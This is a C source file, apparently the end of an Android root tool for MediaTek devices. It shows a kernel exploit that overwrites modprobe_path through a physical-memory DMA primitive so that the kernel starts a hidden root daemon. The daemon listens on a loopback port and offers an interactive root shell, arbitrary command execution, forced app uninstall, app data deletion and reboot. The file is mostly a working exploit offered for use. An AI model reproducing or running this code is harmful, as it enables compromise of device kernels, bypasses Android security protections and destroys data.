        char *mro[] = {(char *)"/system/bin/mount", (char *)"-o", (char *)"remount,ro", (char *)"/back_up", NULL};
        pid_t mp = fork(); if (mp == 0) { execv(mro[0], mro); _exit(127); } if (mp > 0) waitpid(mp, NULL, 0);
    }
    sigaction(SIGALRM, &old_al, NULL); sigaction(SIGSEGV, &old_segv, NULL); sigaction(SIGABRT, &old_abrt, NULL);
    sigaction(SIGTERM, &old_term, NULL); sigaction(SIGINT, &old_int, NULL); sigaction(SIGHUP, &old_hup, NULL);

    if (h) dlclose(h);
    unlink(jar_path);
    flock(lock_fd, LOCK_UN); close(lock_fd);
    return ok;
}

/* 方案二：删 /data/app（原有四重边界）+ 数据目录清理 + Java 清桌面图标与历史孤儿行 */
static int route_method2_deep(const char *pkg, char *out_msg, size_t mcap) {
    if (out_msg && mcap) out_msg[0] = 0;
    if (getuid() != 0 || !valid_pkg_name(pkg) || is_blacklisted_pkg(pkg)) {
        snprintf(out_msg, mcap, "参数或黑名单拒绝"); return 0;
    }
    char lockp[PATH_BUF];
    snprintf(lockp, sizeof(lockp), "%s/.u.lock", g_work);
    int lock_fd = open(lockp, O_CREAT | O_RDWR | O_CLOEXEC, 0600);
    if (lock_fd < 0 || flock(lock_fd, LOCK_EX) != 0) { if (lock_fd >= 0) close(lock_fd); snprintf(out_msg, mcap, "加锁失败"); return 0; }

    int app_removed = do_remove_pkg(pkg);
    if (!app_removed) {
        snprintf(out_msg, mcap, "未删除 /data/app 目标目录（目录不存在或权限/边界拒绝）");
        flock(lock_fd, LOCK_UN); close(lock_fd); return 0;
    }

    char p1[320], p2[320];
    snprintf(p1, sizeof(p1), "/data/data/%s", pkg);
    snprintf(p2, sizeof(p2), "/data/user_de/0/%s", pkg);
    if (!strstr(p1, "..")) nftw(p1, nftw_remove_cb, 16, FTW_DEPTH | FTW_PHYS | FTW_MOUNT);
    if (!strstr(p2, "..")) nftw(p2, nftw_remove_cb, 16, FTW_DEPTH | FTW_PHYS | FTW_MOUNT);
    sync();

    char jar_path[PATH_BUF], bak_dir[PATH_BUF];
    int icon_rows = 0, t_h = 0, o_h = 0;
    if (write_embedded_jar(jar_path, sizeof(jar_path))) {
        snprintf(bak_dir, sizeof(bak_dir), "%s/.deepbak", g_work);
        char out[8192];
        run_java_helper("com.diplay.aid.F", pkg, jar_path, bak_dir, out, sizeof(out), 30);
        const char *p = strstr(out, "ICON_ROWS=");
        if (p) icon_rows = atoi(p + 10);
        p = strstr(out, "TARGET=");
        if (p) t_h = atoi(p + 7);
        p = strstr(out, "ORPHAN=");
        if (p) o_h = atoi(p + 7);
        unlink(jar_path);
    }
    sync();
    flock(lock_fd, LOCK_UN); close(lock_fd);
    snprintf(out_msg, mcap, "已删除应用安装目录（/data/app）与应用数据；桌面库清理目标行 %d、孤儿行 %d（重启后生效）", t_h, o_h);
    (void)icon_rows;
    return 1;
}

static void handle_client(int cs, const char *token) {
    struct timeval snd_tv = {30, 0};
    setsockopt(cs, SOL_SOCKET, SO_SNDTIMEO, &snd_tv, sizeof(snd_tv));
    char header[256];
    if (read_line_exact(cs, header, sizeof(header)) <= 0) { close(cs); return; }
    struct timeval zero_tv = {0, 0};
    setsockopt(cs, SOL_SOCKET, SO_RCVTIMEO, &zero_tv, sizeof(zero_tv));
    char *sp = strchr(header, ' ');
    if (!sp) { close(cs); return; }
    *sp = 0;
    const char *req_tok = header;
    const char *verb = sp + 1;
    if (!token_eq(req_tok, token)) { close(cs); return; }

    if (strcmp(verb, "PING") == 0) {
        char r = (getuid() == 0) ? '1' : '0';
        (void)write(cs, &r, 1);
        close(cs);
        return;
    }

    if (strcmp(verb, "REBOOT") == 0) {
        char r = '1';
        (void)write(cs, &r, 1);
        close(cs);
        sync();
        execl("/system/bin/reboot", "reboot", (char *)NULL);
        reboot(RB_AUTOBOOT);
        _exit(0);
    }

    int is_uninst = (strncmp(verb, "UNINSTALL ", 10) == 0);
    int is_rm = (strncmp(verb, "REMOVE ", 7) == 0);
    int is_exec = (strncmp(verb, "EXEC ", 5) == 0);
    if (is_uninst || is_rm || is_exec) {
        int len = atoi(verb + (is_uninst ? 10 : (is_rm ? 7 : 5)));
        if (len < 0 || len > 65536) { close(cs); return; }
        char *payload = malloc((size_t)len + 1);
        if (!payload) { close(cs); return; }
        int got = 0;
        while (got < len) {
            ssize_t n = read(cs, payload + got, (size_t)(len - got));
            if (n <= 0) break;
            got += (int)n;
        }
        payload[got] = 0;

        if (is_uninst || is_rm) {
            char info[1024];
            int ok = is_uninst ? route_method1_aidl(payload, info, sizeof(info)) : route_method2_deep(payload, info, sizeof(info));
            char rep[1400];
            int rn = snprintf(rep, sizeof(rep), "RESULT=%d\n%s\n", ok ? 1 : 0, info);
            size_t woff = 0, wtot = (size_t)rn;
            while (woff < wtot) { ssize_t w = write(cs, rep + woff, wtot - woff); if (w <= 0) break; woff += (size_t)w; }
            close(cs);
            free(payload);
            _exit(0);
        }

        int out_pipe[2];
        if (pipe(out_pipe) != 0) { close(cs); free(payload); _exit(1); }
        pid_t cp = fork();
        if (cp == 0) {
            close(out_pipe[0]); close(cs);
            dup2(out_pipe[1], STDOUT_FILENO);
            dup2(out_pipe[1], STDERR_FILENO);
            close(out_pipe[1]);
            execl("/system/bin/sh", "sh", "-c", payload, (char *)NULL);
            _exit(127);
        }
        close(out_pipe[1]);
        char buf[8192];
        ssize_t n;
        while ((n = read(out_pipe[0], buf, sizeof(buf))) > 0) {
            ssize_t off = 0;
            while (off < n) {
                ssize_t w = write(cs, buf + off, (size_t)(n - off));
                if (w <= 0) goto exec_done;
                off += w;
            }
        }
    exec_done:
        close(out_pipe[0]);
        waitpid(cp, NULL, 0);
        close(cs);
        free(payload);
        _exit(0);
    }

    if (strcmp(verb, "SHELL") == 0) {
        pid_t cp = fork();
        if (cp == 0) {
            dup2(cs, STDIN_FILENO);
            dup2(cs, STDOUT_FILENO);
            dup2(cs, STDERR_FILENO);
            if (cs > 2) close(cs);
            execl("/system/bin/sh", "sh", (char *)NULL);
            _exit(127);
        }
        close(cs);
        waitpid(cp, NULL, 0);
        _exit(0);
    }

    close(cs);
}

static int run_daemon(const char *work, uid_t orig_uid, int port) {
    snprintf(g_work, sizeof(g_work), "%s", work);
    char token[80];
    const char *env_tok = getenv("MTK_T");

    if (env_tok && valid_token(env_tok)) {
        snprintf(token, sizeof(token), "%s", env_tok);
    } else {
        unsigned char raw[32];
        int uf = open("/dev/urandom", O_RDONLY);
        if (uf < 0) _exit(1);
        ssize_t rn = read(uf, raw, sizeof(raw));
        close(uf);
        if (rn != sizeof(raw)) _exit(1);
        for (int i = 0; i < 32; i++) snprintf(token + i * 2, sizeof(token) - (size_t)(i * 2), "%02x", raw[i]);
        token[64] = 0;

        char tokpath[PATH_BUF];
        snprintf(tokpath, sizeof(tokpath), "%s/.token", work);
        int tf = open(tokpath, O_WRONLY | O_CREAT | O_TRUNC, 0600);
        if (tf < 0) _exit(1);
        if (write(tf, token, 64) != 64) { close(tf); _exit(1); }
        close(tf);
        chmod(tokpath, 0600);
        chown(tokpath, orig_uid, orig_uid);
    }

    pid_t p = fork();
    if (p < 0) _exit(1);
    if (p > 0) _exit(0);
    if (setsid() < 0) _exit(1);
    p = fork();
    if (p < 0) _exit(1);
    if (p > 0) _exit(0);

    char pidpath[PATH_BUF];
    snprintf(pidpath, sizeof(pidpath), "%s/.pid", work);
    int pf = open(pidpath, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (pf >= 0) {
        char pb[32]; int pn = snprintf(pb, sizeof(pb), "%d\n", (int)getpid());
        ssize_t w = write(pf, pb, (size_t)pn); (void)w;
        close(pf);
        chmod(pidpath, 0644);
        chown(pidpath, orig_uid, orig_uid);
    }

    int dn = open("/dev/null", O_RDWR);
    if (dn >= 0) { dup2(dn, 0); dup2(dn, 1); dup2(dn, 2); if (dn > 2) close(dn); }
    signal(SIGCHLD, SIG_DFL);
    signal(SIGPIPE, SIG_IGN);
    setenv("PATH", "/system/bin:/system/xbin:/sbin", 1);
    setenv("ANDROID_ROOT", "/system", 0);
    setenv("ANDROID_DATA", "/data", 0);
    setenv("ANDROID_I18N_ROOT", "/system", 0);
    unsetenv("MTK_T");

    int ls = -1;
    for (int dp = 0; dp < 32 && port + dp <= 65535; dp++) {
        int cand = socket(AF_INET, SOCK_STREAM, 0);
        if (cand < 0) continue;
        int one = 1;
        setsockopt(cand, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
        struct sockaddr_in addr;
        memset(&addr, 0, sizeof(addr));
        addr.sin_family = AF_INET;
        addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
        addr.sin_port = htons((uint16_t)(port + dp));
        if (bind(cand, (struct sockaddr *)&addr, sizeof(addr)) == 0) {
            ls = cand;
            break;
        }
        close(cand);
    }
    if (ls < 0) { close(ls); _exit(0); }
    if (listen(ls, 16) != 0) { close(ls); _exit(1); }

    struct timeval ltv = {2, 0};
    setsockopt(ls, SOL_SOCKET, SO_RCVTIMEO, &ltv, sizeof(ltv));
    int active = 0;
    const int MAX_ACTIVE = 12;
    for (;;) {
        int wst = 0;
        while (waitpid(-1, &wst, WNOHANG) > 0) { if (active > 0) active--; }
        int cs = accept(ls, NULL, NULL);
        if (cs < 0) {
            if (errno == EINTR || errno == EAGAIN || errno == EWOULDBLOCK) continue;
            usleep(10000);
            continue;
        }
        while (waitpid(-1, &wst, WNOHANG) > 0) { if (active > 0) active--; }
        struct timeval ctv = {5, 0};
        setsockopt(cs, SOL_SOCKET, SO_RCVTIMEO, &ctv, sizeof(ctv));
        if (active >= MAX_ACTIVE) { close(cs); continue; }
        pid_t cp = fork();
        if (cp == 0) {
            close(ls);
            handle_client(cs, token);
            _exit(0);
        }
        close(cs);
        if (cp > 0) active++;
    }
}

/* =====================================================================
 * 第五部分：客户端与提权触发
 * ===================================================================== */

static int read_token_from_file(const char *work, char *out, size_t cap) {
    char tp[PATH_BUF];
    snprintf(tp, sizeof(tp), "%s/.token", work);
    int f = open(tp, O_RDONLY);
    if (f < 0) return -1;
    ssize_t n = read(f, out, cap - 1);
    close(f);
    if (n < 32) return -1;
    out[n] = 0;
    out[strcspn(out, "\r\n")] = 0;
    return valid_token(out) ? 0 : -1;
}

static int connect_srv(int port) {
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) return -1;
    struct timeval tv = {30, 0};
    setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    addr.sin_port = htons((uint16_t)port);
    if (connect(s, (struct sockaddr *)&addr, sizeof(addr)) != 0) { close(s); return -1; }
    int one = 1;
    setsockopt(s, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
    return s;
}

static int g_srv_port = 0;

static int ping_daemon_on(int port, const char *tok) {
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) return 0;
    struct timeval tv = {2, 0};
    setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    addr.sin_port = htons((uint16_t)port);
    if (connect(s, (struct sockaddr *)&addr, sizeof(addr)) != 0) { close(s); return 0; }
    int one = 1;
    setsockopt(s, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
    char req[128];
    int n = snprintf(req, sizeof(req), "%s PING\n", tok);
    int ok = 0;
    if (write(s, req, (size_t)n) == n) {
        char r = 0;
        if (read(s, &r, 1) == 1 && r == '1') ok = 1;
    }
    close(s);
    return ok;
}

static int ping_daemon(void) {
    char tok[80];
    if (read_token_from_file(g_work, tok, sizeof(tok)) != 0) return 0;
    if (g_srv_port && ping_daemon_on(g_srv_port, tok)) { g_port = g_srv_port; return 1; }
    int base = g_port;
    for (int dp = 0; dp < 32 && base + dp <= 65535; dp++) {
        if (ping_daemon_on(base + dp, tok)) {
            g_srv_port = base + dp;
            g_port = g_srv_port;
            return 1;
        }
    }
    return 0;
}

static int locate_kernel_image(uint64_t *base_out, uint32_t *size_out) {
    uint64_t dram_base = 0x40000000ULL, dram_size = 0x80000000ULL;
    get_dram_info(&dram_base, &dram_size);
    uint64_t dram_end = dram_base + dram_size;
    if (dram_end > 0xFF000000ULL) dram_end = 0xFF000000ULL;

    /* 1. 先试常见候选基址 */
    uint64_t cands[] = {dram_base + 0x80000ULL, dram_base, 0x40080000ULL, 0x80080000ULL};
    for (int i = 0; i < 4; i++) {
        uint64_t cb = cands[i];
        if (cb < dram_base || cb >= dram_end) continue;
        uint32_t addrs[16], v[16];
        for (int j = 0; j < 16; j++) addrs[j] = (uint32_t)(cb + j * 4);
        if (phys_read_batch(addrs, 16, v) != 0) continue;
        if (v[14] == 0x644d5241u && v[4] >= 0x100000u && v[4] <= 0x10000000u) {
            *base_out = cb; *size_out = v[4];
            return 0;
        }
    }

    /* 2. 在设备树声明的 DRAM 范围（4GB 以内）按 4KB 页对齐搜 "ARMd" 魔数 */
    uint64_t total_pages = (dram_end - dram_base) / 0x1000ULL;
    uint32_t bt[K_BATCH_WORDS], bv[K_BATCH_WORDS];
    printf("在 DRAM [0x%llx, 0x%llx) 内按页对齐搜索内核镜像头 ...\n",
           (unsigned long long)dram_base, (unsigned long long)dram_end);
    for (uint64_t off = 0; off < total_pages; off += K_BATCH_WORDS) {
        uint32_t cnt = (total_pages - off < K_BATCH_WORDS) ? (uint32_t)(total_pages - off) : K_BATCH_WORDS;
        for (uint32_t i = 0; i < cnt; i++) bt[i] = (uint32_t)(dram_base + (off + i) * 0x1000ULL + 0x38ULL);
        if (phys_read_batch(bt, cnt, bv) != 0) continue;
        for (uint32_t i = 0; i < cnt; i++) {
            if (bv[i] == 0x644d5241u) {
                uint64_t cb = dram_base + (off + i) * 0x1000ULL;
                uint32_t ha[8], hv[8];
                for (int j = 0; j < 8; j++) ha[j] = (uint32_t)(cb + j * 4);
                phys_read_batch(ha, 8, hv);
                if (hv[4] >= 0x100000u && hv[4] <= 0x10000000u) {
                    *base_out = cb; *size_out = hv[4];
                    return 0;
                }
            }
        }
    }
    return -1;
}

static int run_modprobe_exploit(void) {
    if (cmdq_selftest() != 0) return -1;
    printf("[+] 物理读写自测通过\n");

    uint64_t kimg_base = 0;
    uint32_t isz = 0;
    if (locate_kernel_image(&kimg_base, &isz) != 0) {
        fprintf(stderr, "未定位到内核 ARM64 镜像头（不支持该平台或内核被压缩/非标准加载）\n");
        cmdq_free_dma();
        return -1;
    }

    uint64_t mp_pa = 0;
    if (find_modprobe_pa(kimg_base, isz, &mp_pa) != 0) {
        fprintf(stderr, "未定位到 modprobe_path\n");
        cmdq_free_dma();
        return -1;
    }
    printf("[+] modprobe_path 物理地址 = 0x%llx\n", (unsigned long long)mp_pa);

    char self_exe[PATH_BUF] = {0};
    ssize_t rl = readlink("/proc/self/exe", self_exe, sizeof(self_exe) - 1);
    if (rl <= 0) { cmdq_free_dma(); return -1; }
    self_exe[rl] = 0;

    char script_path[PATH_BUF], trig_path[PATH_BUF], tok_path[PATH_BUF];
    snprintf(script_path, sizeof(script_path), "%s/.mr.sh", g_work);
    snprintf(trig_path, sizeof(trig_path), "%s/.mr.t", g_work);
    snprintf(tok_path, sizeof(tok_path), "%s/.token", g_work);
    if (strchr(g_work, '\'') || strchr(self_exe, '\'')) { cmdq_free_dma(); return -1; }

    /* 令牌由客户端以自身 uid 创建并持有（0600），守护经环境变量继承，避免跨 SELinux 域读令牌失败 */
    char token[80] = {0};
    if (read_token_from_file(g_work, token, sizeof(token)) != 0) {
        unsigned char raw[32];
        int uf = open("/dev/urandom", O_RDONLY);
        if (uf < 0 || read(uf, raw, sizeof(raw)) != sizeof(raw)) { if (uf >= 0) close(uf); cmdq_free_dma(); return -1; }
        close(uf);
        for (int i = 0; i < 32; i++) snprintf(token + i * 2, sizeof(token) - (size_t)(i * 2), "%02x", raw[i]);
        token[64] = 0;
        int tf = open(tok_path, O_WRONLY | O_CREAT | O_TRUNC, 0600);
        if (tf < 0) { fprintf(stderr, "创建令牌文件失败 errno=%d\n", errno); cmdq_free_dma(); return -1; }
        if (write(tf, token, 64) != 64) { close(tf); cmdq_free_dma(); return -1; }
        close(tf);
        chmod(tok_path, 0600);
    }

    FILE *f = fopen(script_path, "w");
    if (!f) { fprintf(stderr, "创建临时脚本失败 errno=%d\n", errno); cmdq_free_dma(); return -1; }
    fprintf(f, "#!/system/bin/sh\nrm -f -- \"$0\"\nMTK_T='%s' exec '%s' __srv '%s' %d %d\n",
            token, self_exe, g_work, (int)getuid(), g_port);
    fclose(f);
    chmod(script_path, 0755);

    unsigned char bad[4] = {0xff, 0xff, 0xff, 0xff};
    f = fopen(trig_path, "wb");
    if (!f) { unlink(script_path); cmdq_free_dma(); return -1; }
    fwrite(bad, 1, 4, f);
    fclose(f);
    chmod(trig_path, 0755);

    /* 注意：.token 由客户端创建并持有，这里绝不能 unlink，否则客户端 ping_daemon 读不到令牌 */

    int ret = -1;
    if (write_string_phys(mp_pa, script_path) != 0) {
        fprintf(stderr, "写入 modprobe_path 失败（脚本路径长度=%zu）\n", strlen(script_path));
        fflush(stdout);
        write_string_phys(mp_pa, "/sbin/modprobe");
        goto cleanup;
    }

    char verify[256] = {0};
    int vf = open("/proc/sys/kernel/modprobe", O_RDONLY);
    if (vf >= 0) { int n = read(vf, verify, 255); close(vf); if (n > 0) verify[n] = 0; }
    verify[strcspn(verify, "\r\n")] = 0;
    if (strcmp(verify, script_path) != 0) {
        fprintf(stderr, "内核 modprobe 路径核对不符，恢复原值并中止。\n");
        write_string_phys(mp_pa, "/sbin/modprobe");
        goto cleanup;
    }

    printf("[*] 触发内核拉起临时 root 服务 ...\n");
    for (int t = 0; t < 4; t++) {
        if (ping_daemon()) break;
        pid_t cp = fork();
        if (cp == 0) {
            char *args[] = {trig_path, NULL};
            execv(trig_path, args);
            _exit(1);
        }
        if (cp > 0) waitpid(cp, NULL, 0);
        int s = socket(27, SOCK_STREAM, 0); if (s >= 0) close(s);
        for (int w = 0; w < 20 && !ping_daemon(); w++) usleep(80000);
    }

    write_string_phys(mp_pa, "/sbin/modprobe");
    if (ping_daemon()) {
        save_mp_cache(g_work, kimg_base, mp_pa);
        ret = 0;
    }

cleanup:
    unlink(script_path);
    unlink(trig_path);
    cmdq_free_dma();
    return ret;
}

static int ensure_root(void) {
    if (ping_daemon()) return 0;
    if (run_modprobe_exploit() != 0) {
        int ok = 0;
        for (int i = 0; i < 20; i++) {
            if (ping_daemon()) { ok = 1; break; }
            usleep(200000);
        }
        if (!ok) {
            fprintf(stderr, "提权未完成（root 服务未上线）\n");
            return -1;
        }
    }
    printf("[+] Root 后台服务已就绪（uid=0）。\n");
    return 0;
}

static int send_exec_cmd(const char *verb, const char *arg, size_t arg_len, int *reply_one_byte) {
    char tok[80];
    if (read_token_from_file(g_work, tok, sizeof(tok)) != 0) return -1;
    int s = connect_srv(g_port);
    if (s < 0) return -1;

    char header[128];
    int hn;
    if (strcmp(verb, "EXEC") == 0) hn = snprintf(header, sizeof(header), "%s EXEC %zu\n", tok, arg_len);
    else if (strcmp(verb, "REMOVE") == 0) hn = snprintf(header, sizeof(header), "%s REMOVE %zu\n", tok, arg_len);
    else hn = snprintf(header, sizeof(header), "%s %s\n", tok, verb);

    size_t total = (size_t)hn + arg_len;
    char *buf = malloc(total);
    if (!buf) { close(s); return -1; }
    memcpy(buf, header, (size_t)hn);
    if (arg_len > 0 && arg != NULL) memcpy(buf + hn, arg, arg_len);
    ssize_t w = write(s, buf, total);
    free(buf);
    if (w <= 0) { close(s); return -1; }
    shutdown(s, SHUT_WR);

    if (reply_one_byte) {
        char c = 0;
        ssize_t n = read(s, &c, 1);
        *reply_one_byte = c;
        close(s);
        return n == 1 ? 0 : -1;
    }

    char rbuf[8192];
    ssize_t n;
    while ((n = read(s, rbuf, sizeof(rbuf))) > 0) {
        fwrite(rbuf, 1, (size_t)n, stdout);
        fflush(stdout);
    }
    close(s);
    return 0;
}

/* 发送带载荷的卸载指令并读取文本回执：返回 1 成功 / 0 失败 / -1 通信失败；回执详情通过 out_msg 输出 */
static int send_route_cmd(const char *verb, const char *pkg, char *out_msg, size_t mcap) {
    char tok[80];
    if (read_token_from_file(g_work, tok, sizeof(tok)) != 0) return -1;
    int s = connect_srv(g_port);
    if (s < 0) return -1;
    char header[160];
    size_t arg_len = strlen(pkg);
    int hn = snprintf(header, sizeof(header), "%s %s %zu\n", tok, verb, arg_len);
    char *buf = malloc((size_t)hn + arg_len + 1);
    if (!buf) { close(s); return -1; }
    memcpy(buf, header, (size_t)hn);
    memcpy(buf + hn, pkg, arg_len + 1);
    ssize_t w = write(s, buf, (size_t)hn + arg_len);
    free(buf);
    if (w < 0) { close(s); return -1; }
    shutdown(s, SHUT_WR);

    char rb[2048];
    size_t total = 0;
    for (;;) {
        char tmp[1024];
        ssize_t n = read(s, tmp, sizeof(tmp));
        if (n <= 0) break;
        if (total + (size_t)n < sizeof(rb)) { memcpy(rb + total, tmp, (size_t)n); total += (size_t)n; }
    }
    rb[total] = 0;
    close(s);
    int ok = -1;
    if (strncmp(rb, "RESULT=1", 8) == 0) ok = 1;
    else if (strncmp(rb, "RESULT=0", 8) == 0) ok = 0;
    const char *nl = strchr(rb, '\n');
    if (out_msg && mcap) {
        if (nl) snprintf(out_msg, mcap, "%s", nl + 1);
        else snprintf(out_msg, mcap, "%s", rb);
        size_t L = strlen(out_msg);
        while (L > 0 && (out_msg[L-1] == '\n' || out_msg[L-1] == '\r')) out_msg[--L] = 0;
    }
    return ok;
}

static int interactive_shell(void) {
    char tok[80];
    if (read_token_from_file(g_work, tok, sizeof(tok)) != 0) return -1;
    int s = connect_srv(g_port);
    if (s < 0) return -1;
    char header[128];
    int hn = snprintf(header, sizeof(header), "%s SHELL\n", tok);
    if (write(s, header, (size_t)hn) != hn) { close(s); return -1; }

    printf("\n=============================================\n");
    printf("  已进入 root shell（输入 exit 退出当前客户端）\n");
    printf("  后台 root 服务保留；可用 stop 子命令关闭。\n");
    printf("=============================================\n");

    for (;;) {
        struct pollfd fds[2];
        fds[0].fd = STDIN_FILENO; fds[0].events = POLLIN; fds[0].revents = 0;
        fds[1].fd = s; fds[1].events = POLLIN; fds[1].revents = 0;
        int pr = poll(fds, 2, 3000);
        if (pr < 0) { if (errno == EINTR) continue; break; }

        if (fds[1].revents & POLLIN) {
            char buf[8192];
            ssize_t n = read(s, buf, sizeof(buf));
            if (n <= 0) break;
            fwrite(buf, 1, (size_t)n, stdout);
            fflush(stdout);
        } else if (fds[1].revents & (POLLHUP | POLLERR)) {
            break;
        }

        if (fds[0].revents & POLLIN) {
            char buf[4096];
            ssize_t n = read(STDIN_FILENO, buf, sizeof(buf));
            if (n <= 0) shutdown(s, SHUT_WR);
            else {
                ssize_t off = 0;
                while (off < n) { ssize_t w = write(s, buf + off, (size_t)(n - off)); if (w <= 0) goto done; off += w; }
            }
        }
        if (fds[0].revents & POLLHUP) shutdown(s, SHUT_WR);
    }
done:
    close(s);
    printf("\n（已退出当前会话；后台 root 服务仍在运行）\n");
    return 0;
}

static void usage(const char *prog) {
    printf("用法: %s [选项] <命令>\n\n", prog);
    printf("选项:\n");
    printf("  -w <目录>            工作目录（默认 $MTK_WORK_DIR 或 %s）\n", DEFAULT_WORK);
    printf("  -p <端口>            本机回环服务端口（默认 %d）\n", DEFAULT_PORT);
    printf("  --exec-ioctl <hex>   手动指定 EXEC ioctl（跳过自动探测）\n");
    printf("  -P <偏移>            手动指定 pVABase 偏移（配合 --exec-ioctl）\n");
    printf("  -B <偏移>            手动指定 blockSize 偏移（配合 --exec-ioctl）\n\n");
    printf("命令:\n");
    printf("  (无参数) / shell          提权（首次含布局探测，之后秒级复用）并进入 root shell\n");
    printf("  -c \"命令\"                以 root 执行一条命令\n");
    printf("  selftest [--probe]        纯安全自检（只读写自己 DMA 页；--probe 强制重新自动探测布局）\n");
    printf("  uninstall <包名>         方案一：临时白名单 + 直连 AIDL 卸载（不重启，秒级生效，自动恢复原白名单）\n");
    printf("  remove <包名> [--reboot] 方案二：删 /data/app 与数据 + 清桌面图标/孤儿行（兜底；--reboot 自动重启）\n");
    printf("  reboot                   以 root sync 后重启设备\n");
    printf("  stop                     关闭后台 root 服务并清理令牌\n");
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    signal(SIGPIPE, SIG_IGN);

    const char *pos[6] = {0};
    int np = 0, probe_force = 0, do_reboot = 0;
    int manual_cnt = 0;
    const char *env_w = getenv("MTK_WORK_DIR");
    if (env_w && env_w[0]) snprintf(g_work, sizeof(g_work), "%s", env_w);

    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "-w") == 0 && i + 1 < argc) {
            snprintf(g_work, sizeof(g_work), "%s", argv[++i]);
        } else if (strcmp(argv[i], "-p") == 0 && i + 1 < argc) {
            g_port = atoi(argv[++i]);
        } else if (strcmp(argv[i], "--exec-ioctl") == 0 && i + 1 < argc) {
            g_exec_ioctl = (uint32_t)strtoul(argv[++i], NULL, 0); manual_cnt++;
        } else if (strcmp(argv[i], "-P") == 0 && i + 1 < argc) {
            g_p_off = atoi(argv[++i]); manual_cnt++;
        } else if (strcmp(argv[i], "-B") == 0 && i + 1 < argc) {
            g_s_off = atoi(argv[++i]); manual_cnt++;
        } else if (strcmp(argv[i], "--probe") == 0) {
            probe_force = 1;
        } else if (strcmp(argv[i], "--reboot") == 0) {
            do_reboot = 1;
        } else if (strcmp(argv[i], "-h") == 0 || strcmp(argv[i], "--help") == 0) {
            usage(argv[0]);
            return 0;
        } else if (np < 6) {
            pos[np++] = argv[i];
        }
    }
    if (manual_cnt == 3) g_layout_locked = 1;

    if (g_port < 1024 || g_port > 65535 || strlen(g_work) < 4 || strlen(g_work) >= MAX_WORK_LEN - 16 ||
        strstr(g_work, "..") || strchr(g_work, '\'')) {
        fprintf(stderr, "参数无效\n");
        return 2;
    }

    if (np >= 4 && strcmp(pos[0], "__srv") == 0) {
        return run_daemon(pos[1], (uid_t)atoi(pos[2]), atoi(pos[3]));
    }

    mkdir(g_work, 0755);

    if (np >= 1 && strcmp(pos[0], "selftest") == 0) {
        if (probe_force) { char lp[PATH_BUF]; snprintf(lp, sizeof(lp), "%s/.layout", g_work); unlink(lp); }
        int r = cmdq_selftest();
        cmdq_free_dma();
        if (r == 0) { printf("自检通过（只读写了自己申请的 DMA 页）\n"); return 0; }
        printf("自检失败\n");
        return 1;
    }

    if (np >= 1 && strcmp(pos[0], "stop") == 0) {
        if (ping_daemon()) {
            char cmd[PATH_BUF + 64];
            snprintf(cmd, sizeof(cmd), "kill $(cat '%s/.pid') 2>/dev/null", g_work);
            send_exec_cmd("EXEC", cmd, strlen(cmd), NULL);
            usleep(200000);
        }
        char tp[PATH_BUF];
        snprintf(tp, sizeof(tp), "%s/.token", g_work); unlink(tp);
        snprintf(tp, sizeof(tp), "%s/.pid", g_work); unlink(tp);
        printf("已关闭后台 root 服务并清理令牌。\n");
        return 0;
    }

    if (np == 0 || strcmp(pos[0], "shell") == 0) {
        if (ensure_root() != 0) return 1;
        return interactive_shell();
    }

    if (np >= 2 && strcmp(pos[0], "-c") == 0) {
        if (ensure_root() != 0) return 1;
        return send_exec_cmd("EXEC", pos[1], strlen(pos[1]), NULL);
    }

    if (np >= 2 && (strcmp(pos[0], "uninstall") == 0 || strcmp(pos[0], "remove") == 0)) {
        int is_m1 = (strcmp(pos[0], "uninstall") == 0);
        if (!valid_pkg_name(pos[1])) { printf("包名格式不合法\n"); return 1; }
        if (is_blacklisted_pkg(pos[1])) { printf("该包在保护黑名单内，拒绝操作\n"); return 1; }
        if (ensure_root() != 0) return 1;
        char msg[1024];
        int r = send_route_cmd(is_m1 ? "UNINSTALL" : "REMOVE", pos[1], msg, sizeof(msg));
        if (r < 0) { printf("与本机 root 服务通信失败\n"); return 1; }
        printf("%s\n", msg);
        if (r != 1) return 1;
        if (!is_m1) {
            if (do_reboot) { int one = 0; send_exec_cmd("REBOOT", NULL, 0, &one); printf("已发送自动重启指令。\n"); }
            else printf("提示：重启后包管理器完成刷新（可执行本工具 reboot 或手动重启）。\n");
        }
        return 0;
    }

    if (np >= 1 && strcmp(pos[0], "reboot") == 0) {
        if (ensure_root() != 0) return 1;
        int one = 0;
        send_exec_cmd("REBOOT", NULL, 0, &one);
        printf("已发送重启指令。\n");
        return 0;
    }

    usage(argv[0]);
    return 2;
}
